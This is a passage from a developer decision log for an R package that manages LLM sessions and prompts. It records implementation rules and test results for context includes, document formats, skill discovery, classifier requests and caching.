- Tests: test-prompt-sections.R: 8 blocks (49 expectations) after the plan's 12 (preset defaults,
  `tools.disable`, failing tools, rank-0 preset, core replacement, empty overrides, excluded
  sections, fragments); final PASS 185. Evidence: progress/P07.md Task 4.

## D-066 - P07 context blocks: path_inside() containment, dedup on the redacted form, guarded @file includes (2026-10-04)
- Rule: `R/prompt-context.R`; signatures, block formats, orders and budgets are unchanged:
  1. `context_vignette_includes()`, `context_dirs()` and the user-file label test containment with
     P01's `path_inside()`; an `@file` outside the root is dropped.
  2. Blocks are compared by `context_text_hash()`, the hash of `redact(text, "persist")` (the stored
     form), in every dedup and update check (IC-38; `project_instructions_update` announced once);
     `ctx$input$last_hash` and P07 Task 13's `details$dropped` use it.
  3. `context_file_guarded()` drops an `@file` line when `path_class()` gives `control`, `critical`
     or `protected` for the path as written or its symlink target (IC-54; 04 section 9.4), or the
     root-relative path, written or resolved, matches P03's `scan_secret_path_re`; a project under a
     protected directory can include nothing.
  4. `context_provide_update()` cuts each file with `prompt_truncate(..., "prose", sid)`, as
     `context_provide()` does.
- Contract-visible: none.
- Tests: test-prompt-context.R: 4 blocks (20 expectations), incl. "an @file line naming an existing
  file outside the project is dropped", "@file lines never include control, protected or
  secret-shaped project files", "blocks the transcript stores redacted are deduplicated all the same
  (IC-38)"; final PASS 88. Evidence: progress/P07.md Task 5.

## D-067 - P07 compaction threshold: a null compact_at setting disables the cap (2026-10-04)
- Rule: `compact_threshold()` (`R/prompt-compact.R`) reads `setting_get("compact_at")` with no
  `default`, so a `null` setting disables the cap (contract 3.1; 11.2 types it `num|null`); without
  a setting it falls back to `gptr_opt("compact_at")` (the option or 200,000); `Inf` or `NA` in the
  option disables the cap (plan decision 9); no `session` argument (settings are process-wide,
  contract 5). P08's `settings.get` returns the package default for an unset key (progress/P08.md
  Task 3).
- Contract-visible: none (contract 7.7 `compact_threshold(window, max_output, r_cap = 4000)` and the
  formula unchanged).
- Tests: test-prompt-compact.R: 3 blocks (8 expectations), incl. "compact_threshold keeps the
  contract 7.7 signature" and "compact_at comes from the settings service; a null setting disables
  the cap"; final PASS 18. Evidence: progress/P07.md Task 6.
- Amended by D-250 (prompt-1): the formula's `max_output` is capped at half the window.

## D-068 - P15 recorded block content: character cuts, exact secret literals, emptied chunks, unknown usage (2026-10-04)
- Rule: block content (`R/doc-blocks.R`); contract 7.15
  `doc_block_lines(session, turn, site, call_ordinal)` and its attributes are unchanged;
  `doc_drop_ranges()` may return `NULL`:
  1. Dropped code is cut by characters (IC-48, IC-62): `doc_parse_text()` parses it,
     `doc_byte_cols()` maps srcref and parse columns to bytes as R's parser counts (a tab to the
     next multiple of 8); the cut is each dropped expression's exact text plus whole lines touched
     only by dropped expressions, overlapping cuts merged; a cut that does not parse back to exactly
     the kept expressions leaves the chunk as written (as does non-ASCII code that does not parse in
     a C locale).
  2. `doc_join_cut()` removes only the dropped expression's own separator (after it, else before
     it); string literals are never edited.
  3. The arrow rewrite keeps parse data under `sys.source()` (D-064 item 2).
  4. `doc_secret_literals()` turns into `Sys.getenv()` only `STR_CONST` tokens that are exactly
     `"[secret:NAME]"` or `'[secret:NAME]'` (G6 5.6, ambiguity 16); markers a redaction rule writes
     stay (`doc_rule_markers()`, P03 `redact_known_markers()`); `named-secret` markers are still
     rewritten; a remaining marker flags the block through `code_for_history()`.
  5. When every expression of a call is dropped, all its printed output goes too, flat output
     included (IC-48); its `## Decision:` line, bridge digests and artifact references stay; partly
     dropped calls keep flat output (ambiguity 18).
  6. `tokens=` and `cost=` are written only when every assistant message of the turn reports them
     (`doc_turn_usage()`; IC-74 section 5), `tokens=` as `%.0f/%.0f`; `model=` keeps a local tag
     (`ollama/qwen3:8b`).
  7. `doc_wrap_local()` does not indent continuation lines of multi-line strings
     (`doc_string_tails()`); the child name is written with `doc_str_literal()`.
  8. A team or fan-out child without a report gives `## Agent a (<model>):` and S2 text `NA`; a
     child's exported code, taken from its recorded code, flags the team block when a secret marker
     stays (contract 11.5).
- Contract-visible: none.
- Tests: test-doc-blocks.R: 9 blocks (47 expectations) under the two D-068 headers; final PASS 249,
  also under `LC_ALL=C LANG=C`. Evidence: progress/P15.md Task 3.

## D-069 - P07 frozen prompt: floor check uses the frozen audience; cut budgets persist in gptr.frozen (2026-10-04)
- Rule: `R/prompt-sections.R`; contract 7.7 `prompt_freeze(s, opts = list())`, `prompt.freeze`,
  `prompt_floor_check(frozen, project_tokens, skills_budget = 0)` and the IC-71 formula and refusal
  are unchanged:
  1. `prompt_freeze()` renders the floor's project instructions with `human = frozen$human`;
     `context_input()` takes `input$human` before `.d$frozen$human`, so IC-52 withholding matches
     the first message (IC-71).
  2. `gptr.frozen` carries `reinject` (finite, non-negative `project` and `skills`) when the floor
     check cut the budgets; `prompt_frozen_restore()` reads it, else the full budgets
     (`project = Inf`, `skills = 10000`); uncut budgets are not written.
  FIX-3 (P06 `R/session-store.R`): `rebuild_frozen()` (`store_rebuild()`, `replay_rebuild()`) reads
  `human` (else `gptr_can_prompt()`) and `reinject` (`prompt_reinject_read()`) as
  `prompt_frozen_restore()` does; resumed sessions and forks keep both. Closed.
- Contract-visible: `gptr.frozen` gains the optional key `reinject`, like `human` (contract 11:
  readers ignore unknown keys); no section amended.
- Tests: test-prompt-sections.R (12 expectations, final PASS 222): "the floor counts the project
  instructions the frozen audience will be sent (IC-52)", "cut re-injection budgets are recorded in
  gptr.frozen and survive a restore (IC-71)"; FIX-3: test-session-store.R 3 blocks,
  test-session-object.R "a replay cut takes the frozen audience and budget cut of its own path
  (FIX-3)". Evidence: progress/P07.md Task 7; progress/fixes.md Task FIX-3.
- Amended by D-250 (prompt-1): the refusal names `compact_at` when it sets the threshold and hints
  `tools = "minimal"`.

## D-070 - P15 document formats: knitr chunks and labels, unterminated chunks, per-statement agent chunks, inert (2026-10-04)
- Rule: `R/doc-formats.R`; the contract 10.2 row 18 `doc_format` functions and listed helpers keep
  names and arguments; `doc_rmd_chunks()` gains column `closed`: 0. Tests split fixtures with
  `doc_fixture_lines()`, not Task 4's `doc_read()`; they can switch now that Task 4 exists.
  1. Chunks are divided and labelled as knitr 1.52 / xfun 0.61 (ambiguity 26): a chunk ends only at
     a line with exactly its prefix and fence; a begin line with its prefix and fence opens a new
     chunk and leaves the open one unterminated (`closed = FALSE`); header labels are parsed as
     `xfun::csv_options()` does (`alist()` after `quote_label()`, never evaluated); option lines
     count only at the start of the body after the prefix, with `#| ` or the engine's comment
     (`//| ` dot, `--| ` sql), `#| id:` and csv style included; the YAML `label` (else `id`) scalar
     is read directly in plain and quoted forms (no `yaml.load()`, IC-62); labels keep UTF-8 in a C
     locale (knitr escapes them there, so such a label is not located).
  2. Writing into or after an unterminated chunk (calling chunk, agent-chunk run, block, console
     append) signals `gptr_error_doc_write` with `reason = "malformed"`.
  3. All top-level calls of a chunk share its agent-chunk run, assigned one to one in document order
     by `doc_rmd_owner()` (contract 11.5): prompt and `call=` matches, then prompt (never another
     same-prompt call's block, ambiguity 28), then `call=k` (stale); the located call uses its
     runtime prompt hash, others their literals; one call equals `doc_run_owner()`.
  4. When a body line starts with a backtick run at least as long as the owning fence, the agent
     chunk's fence is one backtick longer than that run, and a rewrite lengthens both fences
     (`doc_rmd_refence()`); otherwise the fence is copied.
  5. Inert blocks round-trip exactly (G7 section 3.8): every non-empty line gets one `#~ ` and loses
     exactly one; an undone block is left as is, a live one is not revived; anything but one whole
     block is returned unchanged.
  6. Agent chunk bodies are indented with `doc_indent_lines()` (blank lines unprefixed);
     `doc_rmd_chunk_eval()` reads and writes `#| eval: false` with the chunk's prefix, only among
     its leading option lines.
  7. A transcript with malformed markers (for example a duplicate block id) is not written.
  Site and block fields are read with `[[` (D-064 item 3). Calls inside blockquoted (`> `) chunks
  are not located.
- Contract-visible: none.
- Tests: test-doc-formats.R: "adaptations (D-070)", 10 blocks (66 expectations), incl. "knitr
  reports the labels doc_rmd_chunks() gives" (skipped without knitr); final PASS 105, also under
  `LC_ALL=C LANG=C`. Evidence: progress/P15.md Task 5.
- Open: item 0.

## D-071 - P15 notebook format: Python number repr, big integers kept, nbformat splitting, cells found by metadata (2026-10-04)
- Rule: `R/doc-formats.R`; listed functions keep names and arguments; `nb_json_num()` is vectorised;
  `nb_code_cell()` gains `cell_id = TRUE`: 0. Tests split fixtures with Task 5's test helper, not
  `doc_read()`/`doc_write()` (as D-070 item 0). 1-2. Doubles keep the text they were read with
  (D-158): number tokens outside strings are matched to the parsed numbers in order and each double
  keeps its token (attribute `nb_json`, `nb_keep_numbers()`), written verbatim, integers as read;
  nothing is marked when the counts disagree, and an unmarked double is refused (contract 11.5: only
  `source` and `metadata.gptr` change). 3. Text that is not an nbformat 4 notebook (unparseable, a
  JSON scalar, `nbformat` read exactly) signals `gptr_error_doc_write` with
  `reason = "notebook"`. 4. `nb_source_split()` follows nbformat's `split_lines()` (Python
  `splitlines(True)`: also `\r`, `\v`, `\f`, `\x1c`-`\x1e`, U+0085, U+2028, U+2029);
  `nb_cell_lines()` keeps a final empty line. 5. A calling cell's top-level calls share its
  agent-cell run, assigned by `doc_rmd_owner()` (D-070 item 3); a call nested in a function, loop or
  brace (`top_level = FALSE`) or inside a marker block (`in_block`) owns no cell, and upsert refuses
  it (`reason = "not found"`). 6. Inert cells round-trip exactly (G7 section 3.8, as D-070 item 5);
  a cell already in the requested state is left alone; a notebook where nothing changes is returned
  as written. 7. Notebooks before nbformat 4.5 get agent cells without `id` (`nb_has_cell_ids()`);
  4.5 agent cells carry `"id": "gptr-<id>"`; `nb_cell_ids()` also gives `gptr-<id>` to a cell
  without a `gptr-` id whose `metadata.gptr.id` is `<id>`, unless a cell carries `gptr-<id>` or an
  earlier cell claimed it; cells keep their id when rewritten or made inert; every agent-cell lookup
  goes through `nb_cell_ids()` (`nb_is_agent()`)/`nb_cell_meta()`. 8. `metadata.gptr` is read by its
  exact name (`nb_cell_meta()`), and a new `gptr` key goes in nbformat's sorted key order
  (`nb_put()`). Site, anchor and cell fields are read with `[[` (D-064 item 3).
- Contract-visible: none.
- Tests: test-doc-formats.R: "Task 6 adaptations (D-071)", 9 blocks (63 expectations); the fixture
  and written notebooks equal Python's
  `json.dumps(json.loads(x), indent=1, sort_keys=True, ensure_ascii=False, separators=(",", ": ")) + "\n"`;
  green under `LC_ALL=C LANG=C`; final PASS 228. Evidence: progress/P15.md Task 6.
- Open: item 0.

## D-072 - P17 shared resource layer: array resource paths, unparseable rDepends version is missing, L0 reuse (2026-10-04)
- Rule: `R/ext-plugins.R`; signatures and return shapes are unchanged:
  1. `plugin_type_paths()` reads a gptr manifest's `skills`, `prompts` or `agents` given as a JSON
     array (a list from `json_decode()`) like the Claude bundle keys: each entry through
     `plugin_rel()`, escaping entries dropped with "a path outside the plugin was ignored"; the
     string form (11.12) is unchanged.
  2. `rdepends_missing()` reports an entry whose version text `package_version()` rejects (`1.`,
     `1..2`) as missing (11.13: manifest problems are diagnostics, never errors).
  3. `res_session_id()` delegates to P02's `ext_session_id()` and `res_inside()` to P01's
     `path_inside()`; `res_match()` ignores `NA` candidates and de-duplicates an exact hit;
     `res_register()` skips the `NULL` of an invalid `res_spec()` without a diagnostic.
- Contract-visible: none.
- Tests: test-ext-plugins.R: 4 blocks (13 expectations) under "Task 1 adaptations (D-072)", so later
  P17 counts for this file are 13 higher (IC-74); final PASS 80 (plan 67). Evidence: progress/P17.md
  Task 1.

## D-073 - P13 System 1 vectors: calibration never overstated, methods take args via `...`, base-R NA subscripts (2026-10-04)
- Rule: `R/s1-types.R`; classes, constructors, `gptr_prob()` and the 18 `gptr_s1` methods are those
  of contract 5.2 and 6.6:
  1. Print footer: `<model> . calibrated . <date>` only for `calibrated = TRUE`, `uncalibrated` for
     FALSE (emulation), `calibration unknown` for NA or an absent field (IC-74, 07 section 3).
  2. `as.data.frame.gptr_s1(x, ...)` takes `row.names` from `...` (by name, else the first unnamed
     argument), `Summary.gptr_s1(...)` receives `na.rm` in `...`, and `Ops`/`Math`/`Summary` read
     the generic with `get(".Generic", envir = <method frame>, inherits = FALSE)`; no lint
     suppressions (`tools::checkS3methods()` accepts them).
  3. The `gptr_prob()` example's `gptr()` part runs under
     `@examplesIf exists("gptr", mode = "function")`; Task 9 acceptance 4b-1 runs the full example.
  4. `s1_meta_combine()`: a combined `calibrated` is TRUE only when every part is TRUE, FALSE when
     any part is FALSE, else NA (absent when no part states it); used by `c()`, `[<-` with a
     same-kind System 1 value (not a bare value or an empty subscript) and `vec_ptype2()`; other
     meta fields stay the first part's. Not covered: a direct `vctrs::vec_assign()`/`vec_slice<-`
     keeps `x`'s meta.
  5. `[<-` maps positions by applying the subscript to an index vector, so NA, recycling, names and
     extension follow base R (an all-NA subscript merges no calibration); `[[<-` refuses an NA or
     multi-element subscript (`gptr_error_invalid_argument`); a zero-length `cached` extends with
     NA; every vctrs proxy carries `cached` (NA when unknown), `vec_restore()` leaves it absent only
     when the target has none and no element knows it, and `c()` fills NA for parts without it
     (absent only when no part has it).
- Contract-visible: footer wording for FALSE and NA calibration (contract 5.2's example footer
  unchanged); S3 signatures `as.data.frame.gptr_s1(x, ...)` and `Summary.gptr_s1(...)`.
- Tests: test-s1-types.R: 6 blocks (row.names and na.rm through `...`; unknown calibration prints;
  calibration of `c()`/`[<-` and of vctrs combining; NA subscripts; per-element `cached`). Evidence:
  progress/P13.md Task 1.

## D-074 - P17 skills: hostile frontmatter never stops or stalls discovery; relative skills.paths are project roots (2026-10-04)
- Rule: `R/skill-discover.R`, the frontmatter reader in `R/ext-plugins.R` (skills, templates, agent
  files) and P02's `R/ext-specs.R`; exported signatures and return shapes unchanged:
  1. `skill_parse(path)` never throws: an NA description is "description is required", an NA name
     falls back to the directory name, and any other error is a `builtin:skills` diagnostic
     `<path>: cannot parse the skill: <message>` and `NULL`; interrupts are not caught (contract
     11.13, section 10 `skill` row).
  2. `fm_raw_tags` adds R yaml's `str#na`, `bool#na`, `int#na`, `float#na`, so the IC-71 string keys
     (`name`, `description`, `version`, `model`, `tools`, `argument-hint`) keep `.na` spellings as
     text; other keys keep typed values.
  3. Temporary test-side `local_trust_record()` in test-skill-discover.R; removed by P08 Task 9
     (D-092 item 7), the test passes against the real `trust.get`.
  4. `skill_setting_paths()` returns `list(project, user)`: relative `skills.paths` entries
     (resolved against the project root, `..` included) are project roots after `.gptr/skills`,
     `.agents/skills`, `.claude/skills` (rank 1, or 7 when untrusted as in D-134; origin `project`,
     trust from `trust_ok()`); absolute and home entries are user roots (rank 3); NA entries are
     dropped (IC-52, contract 6.3).
  5. Alias expansion is bounded by item 9's cap (D-151); `fm_chr_list()` returns NULL for a value
     that is not flat (`fm_flat()`), diagnosed
     `allowed-tools must be a list of tool names; it was ignored`; `disable-model-invocation` is
     read only from a logical scalar or a text scalar `true` (any case), else FALSE, never converted
     to text.
  6. The frontmatter read runs under `suppressWarnings()`: an unreadable file gives only the
     `cannot read the file` diagnostic (contract 6.3, 11.13).
  7. Only `~`, `~/` and `~\` entries are home directories (IC-63); any other `~name` entry is a
     relative project root under item 4.
  8. A skill name must match `^[a-z0-9][a-z0-9-]*\z` (PCRE, bytes): `skill_parse()` skips others
     with
     `<path>: name must match ^[a-z0-9][a-z0-9-]*$ to its last character; the skill was skipped`;
     every P02 `perl = TRUE` name and version rule (provider id, tool name and namespace, skill,
     command, setting, env_alias, kind specs, `kind_define()` names, IC-74 `decision.server_min`)
     ends in `\z`, its message still shows `$`. A name the `skill` kind refuses (`Bad_Name`) now
     gets this diagnostic instead of `res_spec()`'s `invalid_spec` one.
  9. `fm_text_problem()` refuses text before yaml runs (`meta = NULL`; the skill is skipped with the
     message, siblings listed), on bytes so invalid UTF-8 never warns: more than 16,384 bytes
     (`invalid YAML frontmatter: too large (more than 16384 bytes)`); more than 1,000 `[`/`{` in all
     or more than 64 `-`/`?` block entries in a row
     (`invalid YAML frontmatter: too deeply nested (...)`); more than 4 merge keys, tags and
     references in all, counting every `<<`, every `!` at the text start or after an ASCII character
     other than a letter, digit or `!`, U+0085, U+2028, U+2029 or a BOM, and every `*name` whose
     `name` (`[0-9A-Za-z_-]+`) also occurs as `&name`
     (`invalid YAML frontmatter: too many merge keys, tags and aliases (more than 4 in all)`;
     D-151).
- Contract-visible: the diagnostics and error strings above (contract 6.3, 11.13 "diagnostics, never
  errors"); P02 name and version rules end in `\z` (messages unchanged); relative and `~name`
  `skills.paths` entries are project content, `project (untrusted)` in an untrusted project
  (contract 6.3, IC-52). No section amended.
- Open: `R/perm-classify.R` (~line 903) still anchors with `$` (P11-A, HANDOFF section 6).
- Tests: test-skill-discover.R: 9 blocks from "NA spellings in SKILL.md frontmatter never stop
  gptr_skills() (IC-71)" to "a skill directory whose name ends in a newline is refused too" (the
  newline-directory and unreadable-file blocks skip on Windows or where the file system refuses);
  test-ext-plugins.R: the 6 `(D-074)` blocks; test-ext-specs.R: "name and version rules refuse a
  trailing newline (PCRE $ matches before one)". Evidence: progress/P17.md Task 2; progress/P02.md
  (post-completion fix).

## D-075 - P07 tool additions: by value only when sendable and callable; hidden never announced; no redeclaring (2026-10-04)
- Rule: `R/prompt-sections.R` (contract 7.7, 9.1, IC-69):
  1. `prompt_tool_addition()`: tools are declared by value only when the adapter of the model's
     `api` declares `tool_addition` and the model does not refuse it (`capabilities$tool_addition`
     and `tool_call` not FALSE; `adp_model_cap(model, "tool_addition", TRUE)`, IC-74).
  2. Only an un-namespaced, non-hidden spec with an `execute` is declared by value; a namespaced
     spec is announced as its member `gptr$<ns>$<name>()`; a `hidden` spec is registered and never
     announced.
  3. Before the first freeze (`prompt_frozen_now()` NULL: no `.d$frozen` or `gptr.frozen` to
     restore, or an IC-52 refreeze) nothing is declared by value; a spec the frozen array will
     declare (`prompt_tool_always()`: no namespace, exposure `"direct"`, an `execute`, not a core
     tool) is registered and not announced; every other non-hidden tool, namespaced `r` members
     included, is announced by the queued member note flushed at the first request.
  4. `prompt_member_spec()` re-validates the modified spec with `gptr_spec("tool", ...)` and keeps
     every field (`render`, extension fields).
  5. A spec whose conversion, schema, member signature line or registration fails is left out with a
     diagnostic before it is registered, and the others are announced; a non-spec `specs` is
     `gptr_error_invalid_argument`.
  6. `prompt_tools_known()` (frozen array plus the `tool_change` messages of the active path and the
     queue): a name the model has by value is not declared again (same spec: no-op; equal
     declaration: implementation replaced; changed declaration or hidden spec: left out with a
     `builtin:prompt`/`add_tools` diagnostic); an announced member line is repeated only when it
     changed; registration replaces the session's earlier rank-0 `session` record
     (`prompt_session_register()`); a spec that another rank-0 session record or a filter would
     shadow is left out with a diagnostic; a spec the winning rank-0 session record already holds
     (any source, e.g. P08's `plugins =`) is announced, not registered again.
  7. Earlier `tool_change` declarations count as known only while the current model takes tool
     additions (P12 drops them otherwise), so after a switch a re-added tool becomes a member; the
     frozen array's declarations always count.
- Contract-visible: none (`session_add_tools(s, specs)`, `session.add_tools`,
  `prompt_section_patch(s, name, text = NULL)` and the message texts unchanged); new
  `builtin:prompt`/`add_tools` diagnostics.
- Open: `claude-haiku-4-5` has `tool_addition = TRUE` but `mid_system = FALSE`, and P12's Anthropic
  adapter sends `tool_addition` only in a mid-conversation system message, so its declarations are
  dropped (P05/P12 decision; HANDOFF section 6). The P08 `gateway_register()` note is discharged by
  `gateway_register_spec()`, the compaction note by D-087 item 10.
- Tests: test-prompt-sections.R: 12 blocks from "tools are declared by value only when the adapter
  and the model take them (IC-74)" to "a member whose signature cannot be built is not registered".
  Evidence: progress/P07.md Task 8.

## D-076 - P13 model-layer wrappers: unknown System 1 usage stays NA, request ids checked, preflight wrappers (2026-10-04)
- Rule: `R/s1-types.R`; the plan's nine wrappers keep their signatures (IC-74, 07 section 5; D-015):
  1. `s1_cost(usage, model)` is NA when a count on a priced component is unknown (NULL or NA) or no
     price is in force, and 0 for a declared zero rate even with unknown counts (P05's
     `usage_cost()`); it reads `usage[["input"]]`/`usage[["output"]]`. The plan assertion
     `s1_cost(list(), rec) == 0` is `NA_real_`.
  2. `s1_usage_log()` writes NULL or NA counts as NA (cost NA); a NULL, scalar NA or empty
     `request_id` gets a fresh id from `usage_row()`; any other value that is not one non-empty
     string is refused there with `gptr_error_invalid_argument` and nothing is appended (D-015
     item 4).
  3. `s1_preflight(model, provider, safety = NULL)` and `s1_prepare(ref, safety = NULL)` delegate to
     L1's `provider_preflight()` and `model_prepare()` (contract 7.5, 07 section 2.1), since the L4
     s1 files may not call L1 (`test-arch-layers.R`).
- Contract-visible: none. The plan-literal forward notes for Tasks 4-8 were discharged by D-078,
  D-080, D-082 and D-115.
- Tests: test-s1-types.R: "s1_cost() keeps unknown tokens and prices unknown and a zero rate known
  (IC-74)", "s1_usage_log() keeps unknown tokens unknown and fills a missing request id (IC-74)",
  "s1_usage_log() refuses a malformed request id rather than replacing it (D-015)", "s1_preflight()
  and s1_prepare() check a model before any request (IC-74)". Evidence: progress/P13.md Task 2.

## D-077 - P13 System 1 wire adapter: parse returns validated canonical answers, usage NA, decision record limits (2026-10-04)
- Rule: `R/s1-client.R`, `tests/testthat/fixtures/jev/` (IC-74, 07 sections 2-3):
  1. `s1_typesafe_parse(model, status, headers, body, questions)` normalises once through
     `s1_parse_answers()` into `list(type = "noul", prob)`,
     `list(type = "choice", choice, probabilities, confidence)` and
     `list(type = "score", score, probabilities, confidence, legend)`; probabilities named in
     request order, `legend` named `"0".."n-1"` (P01's fake shape); a malformed answer in a 200 body
     is an unsignalled `gptr_error_s1_response` with the status and request id.
  2. Answers are validated against the request: extra probability keys, out-of-range probabilities
     or confidences, sums off 1, a choice its probabilities contradict, a score outside
     `[0, levels - 1]` or off its expected level, and unasked questions are
     `gptr_error_s1_response`; tolerances follow TypeSafe's two-decimal rounding (report 04a): 0.005
     per probability for the sum, 0.01 between the chosen and the most probable option, the score's
     as D-078 item 9; an absent confidence or score is recomputed (TypeSafe's formulas, fractional
     score), a present invalid one is an error; an empty or absent probability map is NA (report 04
     section 2.9); a missing choice is the most probable option, the first in request order on a
     tie.
  3. Usage counts that are absent, null or not nonnegative numbers are NA, never 0 (07 section 5;
     D-076).
  4. `s1_question(..., decision = NULL)`: the resolved model's decision record caps options and
     levels by `max_options` and restricts the question type by `types`
     (`gptr_error_invalid_argument`); without a record or `max_options`, TypeSafe's 2-255 options
     and 2-10 levels apply; `labels` must be character without NA (report 04b).
  5. The jev harness omitted `s1_fresh()` and `s1_test_call()` until their callees existed (no lint
     suppressions); Task 5 added `s1_fresh()` and Task 7 restored `s1_test_call()` verbatim.
- Contract-visible: none (contract 8.1, as amended by IC-74, already has the five-argument
  `classify$parse` returning canonical answers).
- Open: none; the forward notes were discharged by D-078 item 2, D-115 item 2, D-120 and simplicity
  P01-S (P01's fake classifier accepts undescribed choice criteria, `{"dog": null}`).
- Tests: test-s1-client.R: "a model's decision record sets the question limits instead of TypeSafe's
  (IC-74)", "answers are validated against the request before they become canonical (IC-74)", "usage
  the service does not report stays unknown (IC-74)". Evidence: progress/P13.md Task 3.

## D-078 - P13 System 1 requests: the model is preflighted and picks its adapter, answers checked, unknowns stay NA (2026-10-04)
- Rule: `R/s1-client.R`; transfer, outcomes, pump, wait, rounds and deduplication are the plan's
  (IC-74, 07 sections 2-3, 5):
  1. `s1_request()` calls `s1_preflight(model, provider, safety = opts$safety)` before any adapter,
     credential or request, and takes the adapter from the checked model's api (the provider's only
     when the model has none); `opts$safety` is the run's frozen safety record (NULL: local-only
     default); a model whose adapter has no classify functions is `gptr_error_invalid_argument`
     before any request.
  2. `classify$parse` receives `questions`; `s1_dispatch()` never re-parses: `s1_check_answers()`,
     `s1_check_answer()` and `s1_check_probs()` validate every adapter's canonical records (exactly
     the question ids and types, `prob` in [0, 1], probabilities named by exactly the options and
     re-keyed to request order, summing to 1 within report 04a's rounding or all NA, confidence in
     [0, 1] or NA and never recomputed, a choice its probabilities support, the fractional score
     they give, a legend named by the levels); a failure is `gptr_error_s1_response` with the
     request id.
  3. Per-request counts sum with `s1_count()`: one request without usage makes the total and
     `s1_cost()` NA (D-076).
  4. `s1_request()` passes `calibrated = NA`; results combine by `s1_meta_combine()`'s rule (TRUE
     only when all say TRUE, FALSE when any says FALSE, else NA; D-073 item 4); Jev answers read
     "calibration unknown" until calibration evidence is recorded (contract 5.2's footer example
     `jev-1.13.0 . calibrated` needs that record).
  5. `s1_engine(model)` is the model's provider id, `"emulated:structured"` for the `s1-emulate`
     api; an adapter result's own `engine` wins.
  6. `s1_active_cap(model)` is `min(gptr.s1_max_active, decision$max_active)` (Clef: 1);
     `gptr.s1_max_active` and `gptr.s1_rounds` must be positive whole numbers
     (`gptr_error_invalid_argument`); per-server admission across calls is D-120's.
  7. The result gains
     `provenance = list(provider, api, execution, locality, digest, server_version, calibration_provenance)`;
     the checked model's discovery fields come before the adapter's, and locality is `"unknown"`
     unless one establishes it.
  8. Adapter-result and transport-condition fields and `opts[["provider"]]`, `opts[["safety"]]` are
     read with `[[` (no partial matching); a request id that is not one non-empty string is ignored;
     a result that is not a list is `gptr_error_s1_response`.
  9. A missing score is filled with, and a given score checked against, the normalised expected
     level `sum(lv * p) / sum(p)`, within `s1_round_tol * (sum(levels) + 1) / min(1, sum(p))`
     (changes D-077 item 2's `s1_parse_score()`).
- Contract-visible: `engine` is the provider id (contract 5.2 as amended by IC-74);
  `gptr.s1_max_active` and `gptr.s1_rounds` refuse values that are not positive whole numbers.
  Forward notes discharged by D-082, D-115 and D-120.
- Tests: test-s1-client.R: "the adapter follows the resolved model's api, not its provider's
  (IC-74)", "the request preflight runs before any adapter, credential or transfer (IC-74)", "a
  model's decision record lowers the requests in flight (IC-74)", "dispatch validates canonical
  answers and never runs a wire parser again (IC-74)", "a score the wire parser fills in passes the
  dispatch check (IC-74)"; the plan's calibration assertion is `expect_identical(..., NA)`.
  Evidence: progress/P13.md Task 4.

## D-079 - P07 gptr_prompt(): a gptr.frozen-only prompt is shown from it, previews queue nothing, session presets (2026-10-04)
- Rule: `R/prompt-sections.R`, one statement of `R/prompt-context.R`:
  1. The view takes `prompt_frozen_now()`: `.d$frozen`, else NULL (a fresh composition) when an
     IC-52 refreeze is pending (`.d$refreeze`), else a read-only `prompt_frozen_restore()` of the
     active path's `gptr.frozen` entry (contract 6.6 "its frozen system blocks").
  2. A preview renders the first message with `preview = TRUE` and drops operator-authority context
     blocks instead of queueing them as `reminder`s in the session memo; the view writes nothing.
  3. `preset` is validated with `preset_record(preset, session_id)` (registered presets plus the
     session's rank-0 records, IC-69), as the composition does; the error (class, message, `arg`,
     `expected`) is unchanged.
- Contract-visible: none (`gptr_prompt(x = NULL, preset = NULL, tokens = TRUE)`, the five
  `gptr_prompt_view` fields of contract 5.11, the attributes `preset` and `tool_names`, and
  `print.gptr_prompt_view()` unchanged).
- Tests: test-prompt-sections.R: "gptr_prompt() shows a prompt kept only in gptr.frozen and writes
  nothing", "gptr_prompt() of a session with a pending refreeze shows the fresh composition", "a
  preview of a session queues no operator message and stores nothing", "gptr_prompt() accepts a
  session's own rank-0 preset (IC-69)". Evidence: progress/P07.md Task 9.

## D-080 - P13 System 1 cache: call identity and choice option order join the key; records are validated (2026-10-04)
- Rule: IC-74 (07-local-ollama.md sections 2-5) changes the plan's key and record rules; the memory
  store, `cache/s1/<2hex>/<sha256>.json` layout, salt, `cache_commit`, mtime touch and 11 record
  fields follow the plan.
  1. `s1_cache_identity(model, images = NULL)` gives
     `list(adapter, digest, server_version, images = list(list(sha256, mime), ...))` without absent
     fields (image list names dropped, bytes hashed in order and never kept);
     `s1_cache_keys(salt, endpoint, model, question, states, identity = NULL)` adds a non-empty
     identity as key field `identity`; Jev's identity is `list(adapter = "typesafe-system-one")`, so
     a new `jev-latest` release still hits (contract 11.9).
  2. A model on P05's Ollama route (`catalog_ollama_route()`: api `ollama-system-one` or provider
     `ollama`) without a digest is `mutable` and its keys are `NA_character_`: `s1_cache_get(NA)` is
     NULL, `s1_cache_put(NA, ...)` stores nothing (a miss under replay); any other key that is not
     64 lower-case hex is `gptr_error_invalid_argument`.
  3. A choice key adds `options` (option names in request order); noul and score keys are unchanged
     (07 section 3).
  4. Unknown counts, probabilities and confidences are JSON null and read back as NA, never 0;
     fields are read with `[[` (07 section 5; D-076).
  5. `s1_cache_answer(record, question)` re-keys probabilities to request order and runs
     `s1_check_answer()`: a record the question cannot produce is a miss (NULL); a score's `legend`
     is rebuilt from the question, never stored (IC-70).
  6. A file that cannot be read or parsed, or whose `key` differs from the key asked, is a miss.
- Forward notes for P13 Tasks 6 and 8 (preflight before keying, a NULL from `s1_cache_answer()` is a
  miss, replay keys with the frozen identity, unknown usage NA): done in D-115 items 2, 6 and 7,
  D-120 item 8 and D-082 item 6.
- Contract-visible: the System 1 cache key gains `identity` and, for a choice, `options` (07
  section 4); without an identity it is contract 11.9's key; unknown record values are null.
- Tests: test-s1-cache.R: IC-74 block (6 tests); one plan assertion changed and one added (item 5).
  Evidence: progress/P13.md Task 5.

## D-081 - P07 request assembly: pending refreeze honoured, thinking clamped, exact names, elided images as sent (2026-10-04)
- Rule: `request_build()` and `prompt_request_context()` change as below; adapter context (contract
  8.1), view, estimate, `default` cache policy and cache key follow the plan.
  1. `prompt_request_frozen(s)` freezes with `refreeze = isTRUE(.d$refreeze)` and consumes the flag,
     as P06 `run_freeze()`, so a resumed foreign file's prompt is rebuilt, never sent (IC-52).
  2. Without a target level the session's level is
     `model_clamp_thinking(target$thinking_levels, .d$thinking)` (IC-74; P06 `run_target()`); a
     target's level wins.
  3. `target[["thinking"]]` and `target[["max_output"]]` are read by exact name (no partial match of
     `thinking_levels`); a non-finite `max_output` gives 8,192.
  4. `prompt_images_elided()` replaces each image whose id is in a path `gptr.image_elision` entry
